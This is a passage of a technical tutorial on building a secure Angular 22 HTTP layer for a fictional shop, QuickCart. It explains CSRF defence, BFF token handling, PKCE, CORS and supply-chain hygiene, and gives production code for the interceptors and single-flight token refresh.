- **`SameSite=Lax` or `Strict`** cookies are not sent on most requests from other sites (the security test only worked because of `SameSite=None`).
- An **anti-forgery token**: the server sets an `XSRF-TOKEN` cookie that JavaScript can read, and Angular's built-in XSRF interceptor copies it into an `X-XSRF-TOKEN` header. An attacker's page can make the browser *send* cookies but cannot *read* them, so it cannot create the header.

```mermaid
sequenceDiagram
  participant AG as Agent browser
  participant EV as Evil page
  participant BFF as QuickCart BFF
  AG->>BFF: GET /admin
  BFF-->>AG: session cookie and XSRF-TOKEN cookie
  EV->>BFF: hidden form POST /api/refunds, cookies attached
  BFF-->>EV: 400, no valid X-XSRF-TOKEN header
  AG->>BFF: Angular POST /api/refunds with X-XSRF-TOKEN
  BFF-->>AG: 200 refund accepted
```

Set it up with `withXsrfConfiguration({ cookieName, headerName })`. The defaults, `XSRF-TOKEN` and `X-XSRF-TOKEN`, match the single-page app setup described in the ASP.NET Core documents. By default, Angular adds the header **only to requests that change data (such as `POST`) to relative URLs**, never to `GET`/`HEAD` or full URLs.

That is one more reason to keep Admin's API on the same origin. Also, `HttpClient` only does the browser half: **the server must send the cookie and check the header.**

**Special cases:**

- **`SameSite=Lax` still sends cookies when the whole page moves with a `GET`.** So a `GET` that changes data (an old `GET /api/refunds/approve?id=...`) can still be forged. Never change data on `GET`.
- **Same-site is not same-origin.** `blog.quickcart.example` is the same *site* as `admin.quickcart.example`, so SameSite does not stop a hacked subdomain. The XSRF token does.
- **Full URLs skip the header.** If someone points Admin at `https://admin-api.quickcart.example/...`, Angular stops adding `X-XSRF-TOKEN` and every write fails. Worse, someone may "fix" it by turning the check off. Keep Admin's API URLs relative, behind the BFF.

> **Limits:** XSRF tokens only matter for requests that log in with cookies. An API that accepts only a token in the `Authorization` header is not open to classic CSRF, because a forged form cannot add that header.

> **Watch out!** XSS beats CSRF protection: a script on your own origin can read `XSRF-TOKEN` and send the header itself. Fix XSS first.

### Where tokens should live, and the BFF

A token works for whoever holds it: **whoever holds it is you**. For example, somebody who has Radha's token *is* Radha, until the token expires. So "where do we store it?" means "who could steal it?"

| Storage | Readable by injected script? | Survives reload? | CSRF risk? | Verdict |
|---|---|---|---|---|
| `localStorage` | Yes, and sendable anywhere | Yes | No | Avoid. One XSS bug leaks long-lived credentials. |
| `sessionStorage` | Yes | Per tab | No | Same problem, shorter exposure. |
| Memory (a signal) | Only while the page is compromised | No | No | Fine for short-lived access tokens. |
| `HttpOnly`, `Secure`, `SameSite` cookie | **No** | Yes | Yes: add SameSite and XSRF | Best, as a BFF session ID. |

The last row is the **Backend for Frontend (BFF)** from the [gateways chapter](#services-gateways). It is now the recommended default for browser apps. The IETF (internet standards group) guidance on OAuth for browser apps ranks it as the most secure:

```mermaid
flowchart LR
  subgraph BROWSER["Browser"]
    NG["Angular Admin<br/>holds no tokens"]
  end
  subgraph ORIGIN["Same origin"]
    BFF["BFF<br/>ASP.NET Core and YARP"]
    TC["Token cache<br/>server side"]
  end
  NG -->|"HttpOnly session cookie<br/>plus X-XSRF-TOKEN"| BFF
  BFF -->|"OIDC code flow with PKCE"| ENTRA["Microsoft Entra ID"]
  BFF --- TC
  BFF -->|"Bearer access token"| ORD["Orders API"]
  BFF -->|"Bearer access token"| CAT["Catalog API"]
```

The browser holds only a cookie with no readable information. The BFF signs in, keeps the tokens and adds them when it passes requests on. It serves the app from the same origin, so there is no CORS and XSRF works with no extra setup. QuickCart's plan:

- **Admin** moves to a BFF now.
- **The Storefront** gets single-flight refresh tonight (access token in memory, refresh token in an `HttpOnly` cookie limited to `/auth`) and a full BFF next quarter.

**The everyday example:** a safe at a hotel reception. You do not carry your passport around the city. You carry a room key that is useless outside the hotel.

But anyone already inside your room (an XSS on your origin) can still ask reception for things in your name. The 16:30 attack did exactly that.

> **Limits:** with a BFF, tokens cannot be stolen from the browser. But it does not make the browser trustworthy. Injected script can still call the BFF as the user while the page is open. The BFF is also in the path of every request, so it needs the health checks and on-call support of any API.

**One exception to know:** Server-Sent Events and WebSockets also need the session cookie and an origin check. A proxy that only handles normal request and response will drop them.

### OIDC, PKCE, MSAL, CORS and the supply chain

Browser sign-in should use OpenID Connect's **authorization code flow with PKCE** (RFC 7636). It works like a coat check with a secret:

1. The app creates a secret and sends only its hash (fingerprint).
2. It gets back a short-lived code.
3. It must show the code *and the secret* to get tokens. So a stolen code is useless.

Here is this flow step by step:

```mermaid
sequenceDiagram
  participant CL as Client, the BFF or MSAL
  participant EN as Microsoft Entra ID
  CL->>CL: invent a random secret, the code verifier
  CL->>EN: authorize request with only the hash of the secret
  EN-->>CL: user signs in, short-lived authorization code comes back
  CL->>EN: token request with the code plus the original secret
  EN->>EN: hash the secret and compare it with the first request
  EN-->>CL: ID token and access token
  Note over CL,EN: a stolen code alone fails the comparison
```

RFC 9700 deprecates the old implicit flow. When there really is no server for a BFF, **MSAL Angular** (`@azure/msal-angular` with `@azure/msal-browser`) is Microsoft's supported way to sign in with **Microsoft Entra ID**. It gives `MsalGuard` and a *class-based* `MsalInterceptor`, registered with `withInterceptorsFromDi()`. Check its docs for the version that supports your Angular major version.

**CORS** is how a server allows another origin to read its responses. JSON bodies, `Authorization` and custom headers like `traceparent` cause an `OPTIONS` **preflight** (a check request first). With cookies, the server must name the exact origin and send `Access-Control-Allow-Credentials: true`.

CORS protects *browsers*, not servers (`curl` ignores it). The easiest rule is to need none: a BFF on the same origin.

> **Watch out!** The most dangerous CORS bug is a server that copies whatever `Origin` arrives into `Access-Control-Allow-Origin` and also allows cookies. Then *any* website can read responses for a signed-in user. Allow a fixed list of origins, never a copied one.

Finally, the **supply chain** (the code that you take from others). Popular npm packages have delivered harmful code before. In 2018, a package changed owner, and the new owner added a harmful dependency. In 2025, a phishing email tricked a maintainer. So:

- commit the lockfile and install with `npm ci`;
- run `npm audit` in CI;
- review dependency pull requests like code;
- keep Angular up to date with `ng update` (v20 left long-term support in November 2026);
- lock any script from a CDN with Subresource Integrity (a check of its fingerprint).

> **Limits:** PKCE protects the authorisation **code** on its way back to the app. It does nothing against a script that already runs on your page, which can simply use the tokens that the app receives. The BFF closes this gap.

### Await inside forEach doesn't wait

`forEach` calls your function for each item and ignores what it returns. An `async` function returns a promise (a result that comes later). So `forEach` moves on at once.

**The everyday analogy:** you hand ten letters to ten friends and shout "all posted!" before any of them reaches a postbox.

```typescript
// Wrong: the message comes first, and errors are lost
items.forEach(async item => await save(item));
console.log('All saved');
```

Two problems follow. The message is early, and a failed save isn't caught by the surrounding code. If the page closes now, some items are lost.

Choose one of these.

```typescript
// One after the other
for (const item of items) {
  await save(item);
}

// All together, then wait
await Promise.all(items.map(item => save(item)));
```

Use the loop when order matters or the server can take only one at a time. Use `Promise.all` for a few independent calls. It rejects on the first failure, but the other calls keep running. `Promise.allSettled` waits for all and tells you which failed.

For hundreds of items, limit how many run at once, or send one batch request. A simple way is to cut the list into groups of ten and await each group.

Say a school page saves ten students (for illustration). Count the results, and show "8 saved, 2 failed" with the two names. The user can then try those two again. Make each save safe to repeat, so a second try doesn't create a student twice.

In a component, also block the button while the save runs. Otherwise an impatient second click starts the same work again.

Write a test where one save fails. The screen must not say that everything worked.

**The mistake:** you show "All saved" without checking each result.

## Modern vs legacy, and the trade-offs

The last column is the bill. Read it before you like the column "Pros" too much.

| Concept | Why | When to use | When NOT to use | Pros | Cons |
|---|---|---|---|---|---|
| **Functional interceptors** | One place for rules that apply to all requests | Auth, tracking, errors, retries, caching | Rules for one endpoint; converting data objects | Tiny; the order is visible in one array | Order bugs are silent |
| **Fetch backend** | Native in browser and Node | Almost always | Upload progress: `withXhr()` | No XHR emulation in SSR | No upload progress |
| **`HttpContextToken`** | Typed settings for one request | Turning interceptor behaviour on or off | Data that the server needs | Never sent over the network | Hard to see unless named well |
| **Single-flight refresh** | One refresh for N 401s | Single-page apps that hold access tokens | Behind a BFF | Ends storms and forced logouts | Small hidden special cases |
| **Retry with jitter** | Survive weak networks | Idempotent reads, temporary failures | Writes without idempotency keys | Big gain on mobile | Multiplies load if done in several layers |
| **Interceptor cache** | Remove repeated reads | Catalogue data that many widgets read | Checkout prices, personal data | Instant repeats | Old data, clearing it |
| **Transfer cache** | No second load after server rendering | Public server-rendered pages | Personal data on pages cached by a CDN | Faster hydration | Larger HTML |
| **Sanitiser, no bypass** | Stops script in bound HTML | Always | Never switch it off | Automatic | Strips some markup |
| **CSP + Trusted Types** | Block injected script and dangerous places | Every production app | Never too early: start in report-only mode | Catch what gets through | Problems with third-party code |
| **XSRF + SameSite** | Stop forged cookie requests | Cookie-authenticated APIs | Bearer-only APIs | Built into Angular and ASP.NET Core | Useless against XSS |
| **BFF** | Tokens never reach the browser | Default for browser apps | Serverless tools: MSAL | Nothing to steal, no CORS | Another service to run |

| Legacy | Modern Angular 22 |
|---|---|
| `HttpClientModule` (deprecated since v18) | `provideHttpClient()` |
| Class `HttpInterceptor` + `HTTP_INTERCEPTORS` | `HttpInterceptorFn` in `withInterceptors([...])` |
| XHR default; `withFetch()` to opt in | Fetch default; `withFetch()` deprecated; `withXhr()` to opt out |
| `toPromise()`; subscribe in `ngOnInit`, unsubscribe in `ngOnDestroy` | `firstValueFrom()`; `httpResource`, `toSignal`, `takeUntilDestroyed` |
| Tokens in `localStorage`, implicit flow | Code flow with PKCE; tokens in a BFF |

React and Vue apps usually wrap `fetch` or use axios interceptors (axios has XSRF cookie and header options; plain `fetch` has none). They add TanStack Query for reads, and they must sanitise raw HTML themselves. Angular includes the client, the chain, XSRF support and the sanitiser.

> **Small test:** Marketing wants the free delivery limit shown at the top of the product page. So a developer adds an `if (req.url.includes('/products/'))` branch to the cache interceptor to also load the delivery limit. Should this be an interceptor, an API service or an `HttpContextToken`?

<details><summary>Answer</summary>

It belongs in an API service. Loading extra data for one page is knowledge about one endpoint, so `ProductApi` (or the page) should request it. Interceptors apply to all requests. A URL check inside one is the warning sign that the rule below describes.

</details>

> **How to choose:** Put rules that apply to every request in interceptors. Put knowledge of specific endpoints in typed API services. Put tokens on the server. If an interceptor needs an `if` for one URL, the knowledge is in the wrong place: give the place that makes the call an `HttpContextToken`.

## The production code

Here is QuickCart's HTTP layer in small files, one job each. The order of the interceptors matters.

> [!IMPORTANT]
> Retry only requests that are safe to repeat. A repeated order or payment can charge a customer twice.

Everything here is for Angular 22. File names use the CLI's style from v20 (`auth-interceptor.ts`). Older projects use endings such as `.interceptor.ts` and `.component.ts`.

**`src/app/core/http/http-context.ts`**

```ts
import { HttpContextToken } from '@angular/common/http';

export const SKIP_AUTH = new HttpContextToken<boolean>(() => false);      // refresh call, public endpoints
export const CACHE_TTL_MS = new HttpContextToken<number>(() => 0);        // 0 = don't cache (opt-in)
export const RETRY_ATTEMPTS = new HttpContextToken<number>(() => 2);
export const TIMEOUT_MS = new HttpContextToken<number>(() => 10_000);     // per attempt
export const SILENT_ERRORS = new HttpContextToken<boolean>(() => false);  // caller shows its own error
export const TRACE_ID = new HttpContextToken<string>(() => '');           // written on the way out
```

**`src/app/core/http/first-party.ts`**

```ts
import { InjectionToken } from '@angular/core';

/** Absolute origins we own besides our own. Behind the BFF this is usually empty. */
export const FIRST_PARTY_ORIGINS = new InjectionToken<readonly string[]>('FIRST_PARTY_ORIGINS', {
  providedIn: 'root',
  factory: () => [],
});

export function isFirstParty(url: string, extraOrigins: readonly string[]): boolean {
  if (url.startsWith('//')) return false;                      // protocol-relative: another host
  if (!/^[a-z][a-z0-9+.-]*:/i.test(url)) return true;          // relative: our own origin
  try { return extraOrigins.includes(new URL(url).origin); } catch { return false; }
}
```

**`src/app/core/http/correlation-interceptor.ts`**

```ts
import { HttpInterceptorFn } from '@angular/common/http';
import { inject } from '@angular/core';
import { FIRST_PARTY_ORIGINS, isFirstParty } from './first-party';
import { TRACE_ID } from './http-context';

const randomHex = (bytes: number) =>
  Array.from(crypto.getRandomValues(new Uint8Array(bytes)), (b) => b.toString(16).padStart(2, '0')).join('');

export const correlationInterceptor: HttpInterceptorFn = (req, next) => {
  if (!isFirstParty(req.url, inject(FIRST_PARTY_ORIGINS))) return next(req);
  const existing = req.headers.get('traceparent');
  const traceId = existing?.split('-')[1] ?? randomHex(16);
  req.context.set(TRACE_ID, traceId);                           // a note for errorInterceptor
  return existing ? next(req) : next(req.clone({ setHeaders: { traceparent: `00-${traceId}-${randomHex(8)}-01` } }));
};
```

**`src/app/core/http/api-error.ts`**

```ts
import { HttpErrorResponse } from '@angular/common/http';
import { TimeoutError } from 'rxjs';

export type ApiErrorKind = 'offline' | 'timeout' | 'validation' | 'unauthenticated' | 'forbidden'
  | 'not-found' | 'conflict' | 'rate-limited' | 'server' | 'unknown';

/** RFC 9457 Problem Details, as ASP.NET Core sends them. */
interface ProblemDetails { title?: string; detail?: string; traceId?: string; errors?: Record<string, string[]>; }

const KIND_BY_STATUS: Readonly<Record<number, ApiErrorKind>> = {
  0: 'offline', 400: 'validation', 422: 'validation', 401: 'unauthenticated', 403: 'forbidden',
  404: 'not-found', 409: 'conflict', 412: 'conflict', 429: 'rate-limited',
};

export class ApiError extends Error {
  constructor(
    message: string,
    readonly kind: ApiErrorKind,
    readonly traceId: string,
    readonly fieldErrors: Readonly<Record<string, readonly string[]>> = {},
  ) {
    super(message);
  }
  /** A short reference a customer can read out to support. */
  get reference(): string { return this.traceId.slice(0, 8).toUpperCase(); }
}

export function toApiError(err: unknown, clientTraceId: string): ApiError {
  if (err instanceof ApiError) return err;
  if (err instanceof TimeoutError) return new ApiError('The server took too long.', 'timeout', clientTraceId);
  if (!(err instanceof HttpErrorResponse)) return new ApiError('Unexpected error.', 'unknown', clientTraceId);

  const problem: ProblemDetails = typeof err.error === 'object' && err.error !== null ? err.error : {};
  const serverTrace = problem.traceId && /^[0-9a-f]{2}-([0-9a-f]{32})-/i.exec(problem.traceId)?.[1];
  const kind = KIND_BY_STATUS[err.status] ?? (err.status >= 500 ? 'server' : 'unknown');
  return new ApiError(problem.detail ?? problem.title ?? 'The request failed.', kind,
    serverTrace || clientTraceId, problem.errors ?? {});
}
```

**`src/app/core/notifier.ts`**

```ts
import { Injectable, signal } from '@angular/core';

@Injectable({ providedIn: 'root' })
export class Notifier {
  private readonly messages = signal<readonly string[]>([]);
  readonly visible = this.messages.asReadonly();
  error(text: string): void { this.messages.update((list) => [...list.slice(-2), text]); }
  dismiss(text: string): void { this.messages.update((list) => list.filter((m) => m !== text)); }
}
```

**`src/app/core/http/error-interceptor.ts`**

```ts
import { HttpInterceptorFn } from '@angular/common/http';
import { inject } from '@angular/core';
import { Router } from '@angular/router';
import { catchError, throwError } from 'rxjs';
import { Notifier } from '../notifier';
import { ApiErrorKind, toApiError } from './api-error';
import { SILENT_ERRORS, TRACE_ID } from './http-context';

const TOAST_KINDS = new Set<ApiErrorKind>(['offline', 'timeout', 'rate-limited', 'server']);

export const errorInterceptor: HttpInterceptorFn = (req, next) => {
  const notifier = inject(Notifier);
  const router = inject(Router);

  return next(req).pipe(
    catchError((err: unknown) => {
      const error = toApiError(err, req.context.get(TRACE_ID));
      if (error.kind === 'unauthenticated') {
        void router.navigate(['/sign-in'], { queryParams: { returnUrl: router.url } });
      } else if (TOAST_KINDS.has(error.kind) && !req.context.get(SILENT_ERRORS)) {
        notifier.error(error.kind === 'offline'
          ? 'You seem to be offline. Check your connection and try again.'
          : `Something went wrong on our side. Ref ${error.reference}`);
      }
      return throwError(() => error);
    }),
  );
};
```

**`src/app/core/http/http-cache.ts`**

```ts
import { HttpEvent, HttpResponse } from '@angular/common/http';
import { Injectable } from '@angular/core';
import { Observable } from 'rxjs';

@Injectable({ providedIn: 'root' })
export class HttpCache {
  private readonly entries = new Map<string, { response: HttpResponse<unknown>; expiresAt: number }>();
  readonly inFlight = new Map<string, Observable<HttpEvent<unknown>>>();

  read(key: string): HttpResponse<unknown> | null {
    const entry = this.entries.get(key);
    if (!entry || entry.expiresAt <= Date.now()) {
      this.entries.delete(key);
      return null;
    }
    return entry.response.clone({ body: structuredClone(entry.response.body) });   // callers can't corrupt it
  }

  write(key: string, response: HttpResponse<unknown>, ttlMs: number): void {
    this.entries.delete(key);
    this.entries.set(key, { response, expiresAt: Date.now() + ttlMs });
    const oldest = this.entries.keys().next().value;            // Map keeps insertion order
    if (this.entries.size > 200 && oldest !== undefined) this.entries.delete(oldest);
  }

  invalidate(pathPrefix: string): void {
    for (const key of [...this.entries.keys()]) if (key.startsWith(pathPrefix)) this.entries.delete(key);
  }

  /** On sign-out and language change. */
  clear(): void {
    this.entries.clear();
    this.inFlight.clear();
  }
}
```

**`src/app/core/http/cache-interceptor.ts`**

```ts
import { HttpInterceptorFn, HttpResponse } from '@angular/common/http';
import { inject } from '@angular/core';
import { finalize, of, share, tap } from 'rxjs';
import { CACHE_TTL_MS } from './http-context';
import { HttpCache } from './http-cache';

/** "/api/cart/lines/42?x=1" becomes "/api/cart". Relative URLs only: we're behind the BFF. */
const family = (url: string) => url.split('?')[0].split('/').slice(0, 3).join('/');

export const cacheInterceptor: HttpInterceptorFn = (req, next) => {
  const cache = inject(HttpCache);
  if (req.method === 'HEAD' || req.method === 'OPTIONS') return next(req);
  if (req.method !== 'GET') {                                   // a successful write invalidates reads
    return next(req).pipe(tap((e) => {
      if (e instanceof HttpResponse && e.ok) cache.invalidate(family(req.url));
    }));
  }

  const ttl = req.context.get(CACHE_TTL_MS);
  if (ttl <= 0) return next(req);
  const key = req.urlWithParams;
  const hit = cache.read(key);
  if (hit) return of(hit);
  const flying = cache.inFlight.get(key);
  if (flying) return flying;                                    // join the call already in the air

  const shared$ = next(req).pipe(
    tap((e) => {
      if (e instanceof HttpResponse && e.ok) cache.write(key, e, ttl);
    }),
    finalize(() => cache.inFlight.delete(key)),
    share(),
  );
  cache.inFlight.set(key, shared$);
  return shared$;
};
```

**`src/app/core/http/retry-interceptor.ts`**

```ts
import { HttpErrorResponse, HttpInterceptorFn } from '@angular/common/http';
import { TimeoutError, retry, throwError, timeout, timer } from 'rxjs';
import { RETRY_ATTEMPTS, TIMEOUT_MS } from './http-context';

const IDEMPOTENT = new Set(['GET', 'HEAD', 'OPTIONS']);
const RETRYABLE = new Set([0, 408, 429, 502, 503, 504]);
const MAX_MS = 5_000;

function retryAfterMs(err: unknown): number | null {
  const header = err instanceof HttpErrorResponse ? err.headers.get('Retry-After') : null;
  if (!header) return null;
  const seconds = Number(header);                               // "5" or an HTTP date
  return Number.isFinite(seconds) ? seconds * 1000 : Math.max(0, Date.parse(header) - Date.now()) || null;
}

export const retryInterceptor: HttpInterceptorFn = (req, next) => {
  // next() is cold: each retry re-subscribes, so auth below us runs again with the newest token.
  const attempt$ = next(req).pipe(timeout(req.context.get(TIMEOUT_MS)));
  if (!IDEMPOTENT.has(req.method)) return attempt$;             // writes are never retried here

  return attempt$.pipe(
    retry({
      count: req.context.get(RETRY_ATTEMPTS),
      delay: (err: unknown, attempt: number) => {
        const transient = err instanceof TimeoutError || (err instanceof HttpErrorResponse && RETRYABLE.has(err.status));
        if (!transient) return throwError(() => err);
        const after = retryAfterMs(err);
        if (after !== null && after > MAX_MS) return throwError(() => err);   // too long: don't come back early
        const ceiling = Math.min(MAX_MS, 300 * 2 ** (attempt - 1));
        return timer(after ?? Math.random() * ceiling);                        // Retry-After, else full jitter
      },
    }),
  );
};
```

**`src/app/core/auth/auth-session.ts`**

```ts
import { isPlatformBrowser } from '@angular/common';
import { HttpClient, HttpContext } from '@angular/common/http';
import { Injectable, PLATFORM_ID, inject, signal } from '@angular/core';
import { Observable, Subscription, finalize, map, shareReplay, switchMap, tap, timer } from 'rxjs';
import { HttpCache } from '../http/http-cache';
import { SKIP_AUTH } from '../http/http-context';

/** Access token in memory only; the refresh token is an HttpOnly cookie scoped to /auth. */
@Injectable({ providedIn: 'root' })
export class AuthSession {
  private readonly http = inject(HttpClient);
  private readonly cache = inject(HttpCache);
  private readonly isBrowser = isPlatformBrowser(inject(PLATFORM_ID));
  private readonly token = signal<string | null>(null);
  private refreshInFlight$: Observable<string> | null = null;
  private proactive: Subscription | null = null;

  readonly accessToken = this.token.asReadonly();

  /** Single flight: every caller during a refresh shares the same request. */
  refresh(): Observable<string> {
    this.refreshInFlight$ ??= this.http
      .post<{ accessToken: string; expiresIn: number }>('/auth/refresh', null, {
        context: new HttpContext().set(SKIP_AUTH, true),
      })
      .pipe(
        tap(({ accessToken, expiresIn }) => {
          this.token.set(accessToken);
          this.scheduleProactiveRefresh(expiresIn);
        }),
        map(({ accessToken }) => accessToken),
        finalize(() => (this.refreshInFlight$ = null)),
        shareReplay({ bufferSize: 1, refCount: false }),
      );
    return this.refreshInFlight$;
  }

  signOut(): void {
    this.proactive?.unsubscribe();
    this.token.set(null);
    this.cache.clear();                                         // shared PCs: leave nothing behind
  }

  /** Refresh a minute early so most users never see a 401. Never on the server. */
  private scheduleProactiveRefresh(expiresInSeconds: number): void {
    if (!this.isBrowser) return;
    this.proactive?.unsubscribe();
    this.proactive = timer(Math.max(0, (expiresInSeconds - 60) * 1000))
      .pipe(switchMap(() => this.refresh()))
      .subscribe({ error: () => this.signOut() });
  }
}
```

**`src/app/core/http/auth-interceptor.ts`**

```ts
import { HttpErrorResponse, HttpInterceptorFn, HttpRequest } from '@angular/common/http';
import { inject } from '@angular/core';
import { catchError, of, switchMap, throwError } from 'rxjs';
import { AuthSession } from '../auth/auth-session';
import { FIRST_PARTY_ORIGINS, isFirstParty } from './first-party';
import { SKIP_AUTH } from './http-context';

const withBearer = (req: HttpRequest<unknown>, token: string | null) =>
  token ? req.clone({ setHeaders: { Authorization: `Bearer ${token}` } }) : req;

export const authInterceptor: HttpInterceptorFn = (req, next) => {
  if (req.context.get(SKIP_AUTH) || !isFirstParty(req.url, inject(FIRST_PARTY_ORIGINS))) {
    return next(req);                                           // never send our token elsewhere
  }
  const session = inject(AuthSession);
  const sentWith = session.accessToken();

  return next(withBearer(req, sentWith)).pipe(
    catchError((err: unknown) => {
      if (!(err instanceof HttpErrorResponse && err.status === 401)) return throwError(() => err);

      const current = session.accessToken();                    // a straggler? someone already refreshed
      const token$ = current !== null && current !== sentWith ? of(current) : session.refresh();
      return token$.pipe(
        catchError(() => {                                      // refresh failed: the session is over
          session.signOut();
          return throwError(() => err);
        }),
        switchMap((token) => next(withBearer(req, token))),     // downstream, so it can't loop
      );
    }),
  );
};
```

Together, `AuthSession` and `authInterceptor` move the access token through these states:

```mermaid
stateDiagram-v2
  [*] --> NoToken
  NoToken --> Refreshing: first 401
  Refreshing --> Refreshing: more 401s share the in-flight refresh
  Refreshing --> Active: refresh returns a token
  Refreshing --> SignedOut: refresh fails
  Active --> Refreshing: one minute before expiry
  Active --> Refreshing: 401 sent with the current token
  Active --> Active: straggler 401 replays with the current token
  Active --> SignedOut: signOut clears token and cache
  SignedOut --> [*]
```

**`src/app/app.config.ts`**

```ts
import { provideHttpClient, withInterceptors, withXsrfConfiguration } from '@angular/common/http';
import { ApplicationConfig } from '@angular/core';
import { provideClientHydration, withHttpTransferCacheOptions } from '@angular/platform-browser';
import { provideRouter, withComponentInputBinding } from '@angular/router';
import { routes } from './app.routes';
import { authInterceptor } from './core/http/auth-interceptor';
import { cacheInterceptor } from './core/http/cache-interceptor';
import { correlationInterceptor } from './core/http/correlation-interceptor';
import { errorInterceptor } from './core/http/error-interceptor';
import { retryInterceptor } from './core/http/retry-interceptor';

const PERSONAL = ['/api/me', '/api/cart', '/api/orders'];

export const appConfig: ApplicationConfig = {
  providers: [
    provideRouter(routes, withComponentInputBinding()),
    provideHttpClient(                                          // no withFetch(): fetch is the v22 default
      withInterceptors([
        correlationInterceptor,   // first out, last back: every request gets a trace ID
        errorInterceptor,         // sees only the final outcome, after retries and refresh
        cacheInterceptor,         // a hit skips everything below
        retryInterceptor,         // each attempt re-runs auth, so retries get fresh tokens
        authInterceptor,          // nearest the network
      ]),
      withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' }),
    ),
    provideClientHydration(                                     // incremental hydration is on by default in v22
      withHttpTransferCacheOptions({ filter: (req) => !PERSONAL.some((p) => req.url.startsWith(p)) }),
    ),
  ],
};
```

**`src/app/catalog/product-api.ts`**

```ts
import { HttpClient, HttpContext, HttpParams } from '@angular/common/http';
import { Injectable, inject } from '@angular/core';
import { Observable } from 'rxjs';
import { CACHE_TTL_MS, SILENT_ERRORS } from '../core/http/http-context';

export interface Product {
  readonly id: string; readonly slug: string; readonly name: string; readonly price: number;
  readonly currency: string; readonly stock: number; readonly descriptionHtml: string; readonly etag: string;
}
export interface Page<T> { readonly items: readonly T[]; readonly page: number; readonly total: number; }
export interface ProductQuery { readonly category?: string; readonly q?: string; readonly sort?: string; readonly page?: number; }

@Injectable({ providedIn: 'root' })
export class ProductApi {
  private readonly http = inject(HttpClient);
  private readonly base = '/api/catalog/products';

  /** Listings change slowly and many widgets ask at once: cache for 30 s. */
  search(query: ProductQuery): Observable<Page<Product>> {
    let params = new HttpParams();                              // immutable: always reassign
    for (const [key, value] of Object.entries(query)) {
      if (value !== undefined && value !== '') params = params.set(key, String(value));
    }
    return this.http.get<Page<Product>>(this.base, { params, context: new HttpContext().set(CACHE_TTL_MS, 30_000) });
  }

  /** Never cached here: price and stock must be fresh. */
  bySlug(slug: string): Observable<Product> {
    return this.http.get<Product>(`${this.base}/${encodeURIComponent(slug)}`);
  }

  /** A 412 means someone else changed it first; the form shows its own message. */
  updatePrice(product: Product, price: number): Observable<Product> {
    return this.http.patch<Product>(`${this.base}/${product.id}`, { price }, {
      headers: { 'If-Match': product.etag },
      context: new HttpContext().set(SILENT_ERRORS, true),
    });
  }
}
```

**`src/app/catalog/product-page.ts`**: a read with `httpResource`, an error reference number, and seller HTML shown only through the sanitiser.

```ts
import { CurrencyPipe } from '@angular/common';
import { httpResource } from '@angular/common/http';
import { Component, input } from '@angular/core';
import { ApiError } from '../core/http/api-error';
import { Product } from './product-api';

@Component({
  selector: 'qc-product-page',
  imports: [CurrencyPipe],
  template: `
    @if (product.hasValue()) {
      @let p = product.value();
      <h1>{{ p.name }}</h1>
      <p class="price">{{ p.price | currency: p.currency }}</p>
      <div class="prose" [innerHTML]="p.descriptionHtml"></div>
    } @else if (product.error()) {
      <p role="alert">We couldn't load this product. Ref {{ ref() }}</p>
      <button type="button" (click)="product.reload()">Try again</button>
    } @else {
      <p aria-busy="true">Loading…</p>
    }
  `,
})
export class ProductPage {
  readonly slug = input.required<string>();                     // from the route, via input binding
  protected readonly product = httpResource<Product>(() => `/api/catalog/products/${encodeURIComponent(this.slug())}`);
  protected ref(): string {
    const error = this.product.error();
    return error instanceof ApiError ? error.reference : '';
  }
}
```

> **Try this yourself:** Write a Vitest test with `provideHttpClientTesting()`. Send three `GET`s, answer each with a 401 using `HttpTestingController.match()`, then assert `expectOne('/auth/refresh')` (exactly one refresh) and that all three repeated requests carry the new `Authorization` header. It is the best test you can write for this interceptor ([Chapter 14](#ng-testing)).

### A small BFF sketch

The Admin BFF is Vivek's ASP.NET Core code. It changes what Angular must do: **nothing at all about tokens.** In short (check the Microsoft.Identity.Web, YARP and antiforgery docs for your versions):

- **Sign-in:** `AddMicrosoftIdentityWebAppAuthentication(...)` runs the OIDC code flow with Entra ID. `EnableTokenAcquisitionToCallDownstreamApi()` with a shared token cache keeps tokens **on the server**.
- **Session cookie:** `HttpOnly`, `Secure`, `SameSite=Lax`, never `None`.
- **Proxy:** YARP (a .NET proxy library) passes `/api/*` on to the real APIs. A rule in it gets a token for the signed-in user and sets `Authorization`.
- **XSRF:** `AddAntiforgery(o => o.HeaderName = "X-XSRF-TOKEN")`. `GET`s write the request token into a readable `XSRF-TOKEN` cookie, and writes that fail `IsRequestValidAsync` are rejected.
- **Same origin:** `MapFallbackToFile("index.html")` serves the Angular app. On Azure, a linked backend in Static Web Apps or Front Door routing can put both behind one host name ([Chapter 16](#ng-azure-deploy)).

Then Angular needs no `AuthSession`, no refresh queue and no `Authorization` header. A 401 just means "sign in again". So API routes should answer 401 and not redirect.

### Production guardrails

"Which line helps me at 3 a.m.?" Suresh asks.

"The fifth," you say. "Every error that a customer sees has a reference. You can search for it."

- [ ] **One interceptor array**, in order and with comments: tracking, error, cache, retry, auth.
- [ ] **No `withFetch()`** in v22 code. Use `withXhr()` only for upload progress.
- [ ] **No tokens in `localStorage`**: at most short-lived access tokens in memory, and a BFF cookie by default.
- [ ] **Single-flight refresh** handles late answers and refresh failure, with a test that proves one refresh for N 401s.
- [ ] **Send tokens and `traceparent` only to your own URLs.** One owner for `traceparent`, and a reference on every error that users see.
- [ ] **Retry only idempotent methods** and temporary failures, with backoff, jitter, `Retry-After` and a maximum.
- [ ] **A timeout on every request.**
- [ ] **Caching is turned on per request**, never for checkout prices or stock, and cleared on sign-out and on language change.
- [ ] **The transfer cache filters out personal endpoints.** Personal HTML is `Cache-Control: private, no-store`.
- [ ] **No `bypassSecurityTrust...` on user content** (enforced by lint), and no raw `innerHTML` writes. Widgets from other companies are reviewed. User HTML is also cleaned on the server.
- [ ] **CSP is enforced** (a nonce for server rendering, hashes for static sites) after a report-only period. **Trusted Types** on Admin.
- [ ] **APIs that log in with cookies** use `SameSite=Lax` or `Strict`, checked XSRF tokens and relative URLs.
- [ ] **`npm ci` with a committed lockfile**, and `npm audit` in CI.

## War stories

The first and the third happened in other shops. Both could have happened at QuickCart.

> **Production war story:** *The retry that placed two orders.* This is a well-known case in mobile shopping apps. An app retries every request when it times out. On a slow network, `POST /orders` succeeds but the response is lost. So the app places a second order, and customers see two charges. **Lesson:** retry only idempotent requests, and give write retries that you cannot avoid an idempotency key. Rohan's pull request was blocked for exactly this, and he now explains the rule to new team members.

